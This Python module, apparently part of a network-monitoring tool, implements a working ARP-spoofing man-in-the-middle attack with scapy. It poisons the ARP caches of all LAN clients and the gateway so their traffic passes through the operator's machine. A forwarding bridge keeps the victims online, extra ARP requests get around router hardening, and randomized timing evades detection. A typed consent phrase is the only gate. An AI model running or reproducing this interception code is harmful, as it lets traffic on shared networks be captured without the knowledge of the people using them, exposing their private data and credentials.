"""arpspoof.py - OPT-IN, authorization-gated whole-LAN capture (bettercap pattern).

WHY THIS EXISTS
  On a normal switched Wi-Fi/Ethernet LAN, a host-only capture only sees its
  own traffic. To monitor OTHER devices' traffic (the user's explicit goal:
  "detects other devices, not just localhost"), the established approach
  (bettercap, ettercap) is ARP-spoof: tell each victim "I am the gateway" and
  tell the gateway "I am the victim", so their traffic routes through you and
  becomes visible to your capture. You then forward it so the LAN keeps working.
  This module implements BOTH the poisoning AND a transparent L2 forwarding
  bridge so poisoned clients stay online.

AUTHORIZATION & SAFETY (non-negotiable)
  * This is OFF by default and ONLY activates with explicit flags.
  * Requires administrator/root (refuses otherwise).
  * Requires the operator to type a confirmation that the LAN is theirs and
    authorized for monitoring.
  * Operates ONLY between discovered LAN clients and the local gateway.
  * Restores original ARP mappings on exit (3x rapid correct replies).
  * Never targets external networks or third parties.
  This matches the pentest hard-lines: authorized-only, no live/illegal targets.

The packet-construction logic is unit-testable WITHOUT injecting (build_spoof
returns the bytes); live injection + the forwarding bridge are gated behind
admin + confirmation.
"""
from __future__ import annotations

import os
import sys
import time
import random
import threading
import queue

_HERE = os.path.dirname(os.path.abspath(__file__))


_BRIDGE_ERRS = 0
_BRIDGE_ERR_CAP = 5


def is_admin() -> bool:
    try:
        import ctypes
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        try:
            return os.geteuid() == 0
        except Exception:
            return False


# Live status of the spoof loop. The web UI uses this to tell the truth: if
# scapy/Npcap is missing or sendp fails, "WHOLE-LAN ACTIVE" must NOT be shown.
_STATE = {"active": False, "error": "", "clients": 0, "cycles": 0}


def status() -> dict:
    return dict(_STATE)


def is_active() -> bool:
    return bool(_STATE.get("active"))


def _scapy_mac(mac: str) -> str:
    """Return a colon-separated MAC that scapy parses as real bytes.

    netmon stores MACs dashed-uppercase ("F8-3D-C6-..."). scapy's mac2str()
    only understands colons; given a dashed string it silently falls back to
    the ASCII bytes of the first 6 characters, so Ether(dst="06-0d-...")
    transmits to 30:36:2d:30:64:2d and the spoof is ignored by every client.
    """
    return str(mac).strip().replace("-", ":").lower()


def _forward_action(pkt, attacker_mac: str, gateway_mac: str, clients: dict,
                    attacker_ip: str = ""):
    """Return (src_mac, dst_mac) for a frame to forward, or None.

    Pure decision helper, so the bridge's loop-prevention/attacker rules can be
    unit-tested without injecting. The bridge queues the packet and a sender
    thread calls sendp(), so the sniff thread does not block on the adapter.
    """
    from scapy.all import Ether, IP
    if Ether not in pkt or IP not in pkt:
        return None
    eth = pkt[Ether]
    ip = pkt[IP]
    atk_s = _scapy_mac(attacker_mac).upper()
    # Loop prevention: never re-emit a frame we just created.
    if eth.src.upper() == atk_s:
        return None
    # Never forward the monitor's own traffic: that duplicates the host's
    # download/upload and adds a second path (whole-LAN slowed the host too).
    if attacker_ip and (ip.src == attacker_ip or ip.dst == attacker_ip):
        return None
    gw_s = _scapy_mac(gateway_mac).upper()
    client_macs_s = {ip_: _scapy_mac(m).upper() for ip_, m in clients.items()
                     if m and m != "?"}
    client_mac_set = set(client_macs_s.values())
    # Upload: a client's frame addressed to us (spoofed gateway) -> gateway.
    if eth.dst.upper() == atk_s and eth.src.upper() in client_mac_set:
        return (atk_s, gw_s)
    # Download: a gateway frame addressed to us (spoofed victim) -> client.
    if eth.dst.upper() == atk_s and ip.dst in client_macs_s:
        return (atk_s, client_macs_s[ip.dst])
    return None


def build_spoof(victim_ip: str, victim_mac: str, gateway_ip: str,
                attacker_mac: str) -> bytes:
    """Construct a gratuitous ARP reply: 'gateway_ip is at attacker_mac',
    sent to the victim. Returns raw bytes (testable without injection).

    Layered here manually (not via scapy) so the construction is auditable
    and unit-testable in isolation.
    """
    def mac_bytes(m):
        return bytes(int(x, 16) for x in str(m).replace("-", ":").split(":"))

    dst = mac_bytes(victim_mac)
    src = mac_bytes(attacker_mac)
    eth = dst + src + b"\x08\x06"  # EtherType ARP
    # ARP: htype=1, ptype=0x0800, hlen=6, plen=4, op=2 (reply)
    arp = (b"\x00\x01" b"\x08\x00" b"\x06" b"\x04" b"\x00\x02"
           + src                                   # sender MAC (=attacker)
           + _ip_bytes(gateway_ip)                 # sender IP (=gateway, spoofed)
           + dst                                   # target MAC (=victim)
           + _ip_bytes(victim_ip))                 # target IP (=victim)
    return eth + arp


def _ip_bytes(ip: str) -> bytes:
    return bytes(int(x) for x in ip.split("."))


def confirm_authorization(subnet: str) -> bool:
    """Require an explicit typed confirmation. Returns True only if the
    operator types the exact phrase. Never auto-approves."""
    phrase = "YES-I-AM-AUTHORIZED"
    print("\n" + "=" * 60)
    print("  ARP-SPOOF WHOLE-LAN CAPTURE  —  AUTHORIZATION REQUIRED")
    print("=" * 60)
    print(f"  Target LAN : {subnet}")
    print("  This will ARP-spoof LAN clients <-> gateway so their traffic")
    print("  becomes visible to YOUR monitor. It must be YOUR authorized LAN.")
    print("  ARP tables are restored on exit. Illegal use is your liability.")
    print(f"  Type exactly: {phrase}")
    print("=" * 60)
    try:
        ans = input("  confirm > ").strip()
    except (EOFError, KeyboardInterrupt):
        return False
    return ans == phrase


def _forward_bridge(gateway_ip: str, gateway_mac: str, clients: dict,
                    attacker_mac: str, attacker_ip: str, iface, stop_event):
    """Transparent L2 forwarding so poisoned clients keep internet access.

    Runs as a daemon thread during the authorized ARP-spoof session. The sniff
    thread classifies each frame with _forward_action and puts it on a bounded
    queue; a sender thread calls sendp(). That decouples sniffing from the Wi-Fi
    adapter (the old per-packet sendp in the sniffer added latency/drops) and
    forwards as far as the adapter allows. Loop-prevention and the monitor's
    own traffic are handled by _forward_action.
    """
    from scapy.all import sniff, Ether, sendp
    # Bounded queue: if the adapter can't keep up, drop the newest frame
    # instead of growing memory without bound. It is a burst buffer, not a log.
    q = queue.Queue(maxsize=20000)

    def _sender():
        while not (stop_event and stop_event.is_set()):
            try:
                fwd = q.get(timeout=0.5)
            except queue.Empty:
                continue
            if stop_event and stop_event.is_set():
                break
            try:
                sendp(fwd, verbose=False, iface=iface)
            except Exception as e:
                global _BRIDGE_ERRS
                if _BRIDGE_ERRS < _BRIDGE_ERR_CAP and "stop" not in str(e).lower():
                    _BRIDGE_ERRS += 1
                    print(f"[bridge!] forward error ({_BRIDGE_ERRS}/{_BRIDGE_ERR_CAP}): {e}",
                          file=sys.stderr)

    sender = threading.Thread(target=_sender, daemon=True)
    sender.start()

    def _cb(pkt):
        try:
            action = _forward_action(pkt, attacker_mac, gateway_mac, clients,
                                     attacker_ip)
            if not action:
                return
            fwd = pkt.copy()
            fwd[Ether].src = action[0]
            fwd[Ether].dst = action[1]
            try:
                q.put_nowait(fwd)
            except queue.Full:
                # Sender is behind; drop the newest frame rather than grow.
                pass
        except Exception as e:
            global _BRIDGE_ERRS
            if _BRIDGE_ERRS < _BRIDGE_ERR_CAP and "stop" not in str(e).lower():
                _BRIDGE_ERRS += 1
                print(f"[bridge!] forward error ({_BRIDGE_ERRS}/{_BRIDGE_ERR_CAP}): {e}",
                      file=sys.stderr)

    try:
        sniff(store=0, prn=_cb, iface=iface,
              stop_filter=lambda p: bool(stop_event and stop_event.is_set()))
    except Exception:
        pass


def _resolve_scapy_iface(iface):
    """Map an ipconfig/tshark interface label to a scapy interface name.

    detect_self() reports the Windows connection name ("Wireless LAN Wi-Fi"),
    but scapy knows the adapter as "Wi-Fi"; passing the wrong label makes
    sendp fail with "Interface ... not found".
    """
    if not iface:
        return iface
    try:
        from scapy.all import conf
    except Exception:
        return iface
    ifaces = list(conf.ifaces.values())
    names = {i.name for i in ifaces}
    if iface in names:
        return iface
    tail = str(iface).split()[-1]
    for i in ifaces:
        cands = {i.name, getattr(i, "description", ""),
                 getattr(i, "friendlyname", "")}
        if iface in cands or tail in cands:
            return i.name
    try:
        from netmon import discover
        ip = discover.detect_self()[0]
    except Exception:
        ip = None
    if ip:
        for i in ifaces:
            if getattr(i, "ip", "") == ip:
                return i.name
    return iface


def run_arpspoof(gateway_ip: str, gateway_mac: str, clients: dict,
                 attacker_mac: str, duration: int = 60, stop_event=None,
                 iface=None, attacker_ip: str = ""):
    """Live ARP-spoof loop WITH transparent forwarding bridge.

    Injects spoofed ARP replies to clients + gateway, forwards their traffic so
    they stay online, and restores on exit. Runs the bridge as a daemon thread.

    Returns number of spoof cycles run.
    """
    try:
        from scapy.all import sendp, Ether, ARP
    except Exception as e:
        _STATE.update({"active": False, "error": f"scapy/Npcap unavailable: {e}"})
        print(f"[!] ARP-spoof unavailable: {e}")
        return 0
    iface = _resolve_scapy_iface(iface)
    # scapy needs colon MACs; netmon stores dashed ones. Normalize ONCE here so
    # the spoof loop, the forwarding bridge and the restore step all agree.
    gateway_mac = _scapy_mac(gateway_mac)
    attacker_mac = _scapy_mac(attacker_mac)
    clients = {ip: _scapy_mac(m) for ip, m in clients.items()
               if m and m != "?"}
    # Start transparent forwarding so poisoned clients keep connectivity.
    bridge = threading.Thread(
        target=_forward_bridge,
        args=(gateway_ip, gateway_mac, clients, attacker_mac, attacker_ip,
                                     iface, stop_event),
        daemon=True)
    bridge.start()
    cycle = 0
    start = time.time()
    _STATE.update({"active": True, "error": "", "clients": len(clients), "cycles": 0})
    try:
        while True:
            if stop_event and stop_event.is_set():
                break
            if duration and (time.time() - start) >= duration:
                break
            for vip, vmac in clients.items():
                if vip == gateway_ip:
                    continue
                # tell victim: gateway is us
                sendp(Ether(dst=vmac) / ARP(op=2, pdst=vip, hwdst=vmac,
                                           psrc=gateway_ip, hwsrc=attacker_mac),
                      verbose=False, iface=iface)
                # tell gateway: victim is us
                sendp(Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip,
                                                 hwdst=gateway_mac, psrc=vip,
                                                 hwsrc=attacker_mac),
                      verbose=False, iface=iface)
                # Some routers drop unsolicited ARP *replies* (hardening) but
                # still refresh the sender's cache entry from an ARP request.
                # Without this the gateway keeps sending downloads straight to
                # the victim and they stay invisible to the capture.
                sendp(Ether(dst=gateway_mac) / ARP(op=1, pdst=gateway_ip,
                                                 hwdst=gateway_mac, psrc=vip,
                                                 hwsrc=attacker_mac),
                      verbose=False, iface=iface)
            cycle += 1
            _STATE["cycles"] = cycle
            # jitter so the poison pattern is not a fixed 2s beacon
            time.sleep(random.uniform(1.5, 4.0))
    except Exception as e:
        _STATE["error"] = str(e)
        print(f"[!] ARP-spoof stopped: {e}")
    finally:
        _STATE["active"] = False
        _restore(clients, gateway_ip, gateway_mac, attacker_mac, iface)
        if stop_event is not None:
            stop_event.set()
    return cycle


def _restore(clients, gateway_ip, gateway_mac, attacker_mac, iface=None):
    """Send 3 rapid rounds of correct ARP replies so clients/gateway re-learn
    true mappings (used on clean exit and Ctrl-C)."""
    from scapy.all import sendp, Ether, ARP
    gateway_mac = _scapy_mac(gateway_mac)
    clients = {ip: _scapy_mac(m) for ip, m in clients.items() if m and m != "?"}
    try:
        for _ in range(3):
            for vip, vmac in clients.items():
                if vip == gateway_ip:
                    continue
                sendp(Ether(dst=vmac) / ARP(op=2, pdst=vip, hwdst=vmac,
                                           psrc=gateway_ip, hwsrc=gateway_mac),
                      verbose=False, iface=iface)
                sendp(Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip,
                                                 hwdst=gateway_mac, psrc=vip,
                                                 hwsrc=vmac), verbose=False,
                      iface=iface)
            time.sleep(0.2)
        print("[+] ARP tables restored")
    except Exception as e:
        print(f"[!] restore failed (manual fix may be needed): {e}")
